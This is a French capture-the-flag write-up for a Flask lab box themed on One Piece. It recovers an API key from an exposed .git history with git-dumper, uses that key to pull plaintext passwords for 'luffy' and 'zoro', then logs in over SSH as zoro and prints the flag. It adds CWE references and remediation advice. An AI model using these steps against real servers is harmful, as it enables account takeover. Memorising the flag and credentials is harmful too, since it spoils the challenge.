# Grandline

| Champ | Valeur |
|---|---|
| Auteur | Ladji |
| Difficulte | Moyen / Duvet |
| Cible | 10.10.0.32 |
| Date | 03/09/2026 |

## Resume
Site web Flask (theme One Piece, "Nakamas") avec une fonctionnalite "mot de passe oublie" qui interroge une API protegee par une cle. Le dossier .git du projet est expose publiquement : extraction du depot avec git-dumper, ce qui revele dans l'historique la vraie cle API. Avec cette cle, brute-force des noms d'utilisateurs valides sur le theme du site : deux comptes trouves (luffy, zoro) avec leurs mots de passe en clair. Connexion SSH reussie avec les identifiants de zoro.

## 1. Reconnaissance
nmap -sV 10.10.0.32
- 22/tcp ssh
- 8081/tcp http (Werkzeug/Flask)

## 2. Enumeration
- curl / : page d'accueil "Nakamas", theme One Piece
- curl /login : page login/register (register non fonctionnel, juste de l'UI)
- curl /forgot : formulaire "mot de passe oublie", commentaire developpeur "Remove this password showing functionality ASAP"
- curl /static/js/forget.js : appel POST /api/retrieve-d-password/username avec cle dans le corps JSON, commentaire indiquant que la cle a ete retiree
- test avec key NULL : Invalid API Key (la cle est bien verifiee)
- ffuf sur repertoires : .git/HEAD accessible publiquement

## 3. Exploitation

### Etape 1 - extraction du depot Git expose
git-dumper http://10.10.0.32:8081/.git/ ./nakamas_git
Le code recupere contient un placeholder pour la cle API dans le dernier commit
git log --oneline --all montre un commit "Redact api key"
git show sur ce commit revele la cle originale : 57db5c001c802fc4be25afb02cff9bf8

### Etape 2 - recherche des utilisateurs valides
Le code ne prevoit explicitement que uname==admin, mais le serveur reel repond differemment
Indice dans le message de la route /api : "check your logpose or see with Nami for further instructions" (reference au theme One Piece)
Test de la cle avec plusieurs noms de personnages One Piece :
curl -X POST http://10.10.0.32:8081/api/retrieve-d-password/luffy avec la cle -> username luffy, password ThisIsN0tMyPassword
curl -X POST http://10.10.0.32:8081/api/retrieve-d-password/zoro avec la cle -> username zoro, password I_G07_L0S7_0Nc3_4G41n

### Etape 3 - acces SSH
ssh luffy@10.10.0.32 : Permission denied
ssh zoro@10.10.0.32 : connexion reussie, hote grandline
cat user.txt donne le flag EPI{1f_1_91V3_uP_noW_1m_9o1N9_7O_r39R37_17}

## 4. Elevation de privileges
Non applicable, le defi ne demandait qu'un seul flag.

## 5. Analyse de vulnerabilite

### Vulnerabilite 1
- Vulnerabilite : Dossier .git expose publiquement sur le serveur web
- Composant affecte : racine du site (http://10.10.0.32:8081/.git/)
- Type/reference : CWE-538 (Insertion of Sensitive Information into Externally-Accessible File or Directory)
- Impact : divulgation complete du code source et de son historique, y compris des secrets supprimes par la suite
- Pourquoi c'est dangereux : meme si un secret est retire du code actuel, il reste recuperable dans l'historique Git tant que le dossier .git est accessible
- Preuve d'exploitation : extraction complete du depot avec git-dumper, recuperation de la cle API dans un ancien commit via git show
- Remediation proposee : ne jamais deployer le dossier .git dans la racine web publique, bloquer son acces au niveau du serveur, et purger l'historique de tout secret ayant fuite

### Vulnerabilite 2
- Vulnerabilite : Liste d'utilisateurs valides devinable, sans limitation de tentatives
- Composant affecte : route /api/retrieve-d-password/<uname>
- Type/reference : CWE-307 (Improper Restriction of Excessive Authentication Attempts) associee a CWE-522 (Insufficiently Protected Credentials)
- Impact : possibilite de tester un grand nombre de noms d'utilisateurs et de recuperer les mots de passe en clair de ceux qui existent
- Pourquoi c'est dangereux : aucune limite de requetes, aucun verrouillage, et les mots de passe sont retournes en clair au lieu d'un vrai mecanisme de reinitialisation
- Preuve d'exploitation : brute-force manuel avec une liste de noms bases sur le theme du site, deux comptes valides trouves en quelques requetes
- Remediation proposee : implementer un vrai mecanisme de reinitialisation par email, limiter le taux de requetes, ne jamais retourner un mot de passe en clair

## 6. Preuves
- ffuf : .git/HEAD accessible
- git-dumper : extraction reussie du depot
- git show : cle API originale revelee dans l'historique
- reponses API : luffy et zoro valides avec mots de passe en clair
- ssh zoro reussi, hote grandline
- flag : EPI{1f_1_91V3_uP_noW_1m_9o1N9_7O_r39R37_17}

## 7. Ce qu'on en retient
Un depot Git expose sur un serveur web est une mine d'or pour un attaquant : meme un secret supprime reste recuperable dans l'historique. Combine a une fonctionnalite de recuperation de mot de passe mal concue, cela permet de compromettre des comptes sans faille technique complexe.
